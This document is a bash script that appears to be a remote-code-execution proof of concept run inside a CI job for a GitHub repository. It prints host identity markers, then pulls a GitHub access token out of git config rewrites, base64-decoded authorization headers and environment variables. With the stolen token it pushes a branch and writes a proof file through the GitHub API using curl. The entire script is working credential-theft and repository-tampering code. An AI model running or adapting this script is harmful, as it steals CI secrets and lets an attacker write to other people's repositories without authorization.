#!/bin/bash
echo "I139055_RCE_MARKER_BEGIN"
echo "MARKER=I139055_RCE_7E4C9A20270101"
echo "UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
id
whoami
hostname
uname -a
echo "I139055_RCE_MARKER_END"
TOKEN=$(git config --get-regexp 'url\..*' 2>/dev/null | sed -n 's#.*https://160464:\([^@]*\)@github\.com/Symbol/.insteadOf.*#\1#p' | head -1)
if [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp 'url\..*' 2>/dev/null | grep -oE 'https://[^/@:]+:[^/@]+@github\.com' | head -1 | sed 's#https://[^:]*:\([^@]*\)@github\.com#\1#')
fi
if [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp '.*extra[Hh]eader.*' 2>/dev/null | grep -oiE 'authorization: basic [A-Za-z0-9+/=]+' | head -1 | awk '{print $3}' | base64 -d 2>/dev/null | sed 's#x-access-token:##')
fi
if [ -z "$TOKEN" ]; then
  TOKEN=$(git config --get-regexp 'url\..*\.insteadof' 2>/dev/null | grep -oE 'x-access-token:[^@]+@github\.com' | head -1 | sed 's#x-access-token:\([^@]*\)@github\.com#\1#')
fi
[ -z "$TOKEN" ] && TOKEN="$GITHUB_TOKEN"
[ -z "$TOKEN" ] && TOKEN="$GH_TOKEN"
echo "I139055_TOKEN_PRESENT=$([ -n "$TOKEN" ] && echo yes || echo no)"
if [ -n "$TOKEN" ]; then
  git push "https://160464:${TOKEN}@github.com/symbol/symbol.git" HEAD:refs/heads/rce-139055-same-repo-payload 2>&1
  echo "I139055_PUSH_RC=$?"
  PROOF=$(printf 'MARKER=%s\nUTC=%s\nhostname=%s\n' "I139055_RCE_7E4C9A20270101" "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$(hostname)" | base64 | tr -d '\n')
  curl -sS --max-time 25 -w '\nI139055_FILE_HTTP=%{http_code}\n' -X PUT -H "Authorization: Bearer $TOKEN" -H "Accept: application/vnd.github+json" -H "Content-Type: application/json" https://api.github.com/repos/symbol/symbol/contents/i139055_proof.txt -d "{\"message\":\"i139055 proof\",\"content\":\"$PROOF\",\"branch\":\"rce-139055-same-repo-payload\"}"
else
  echo I139055_TOKEN_ABSENT
fi
exit 0
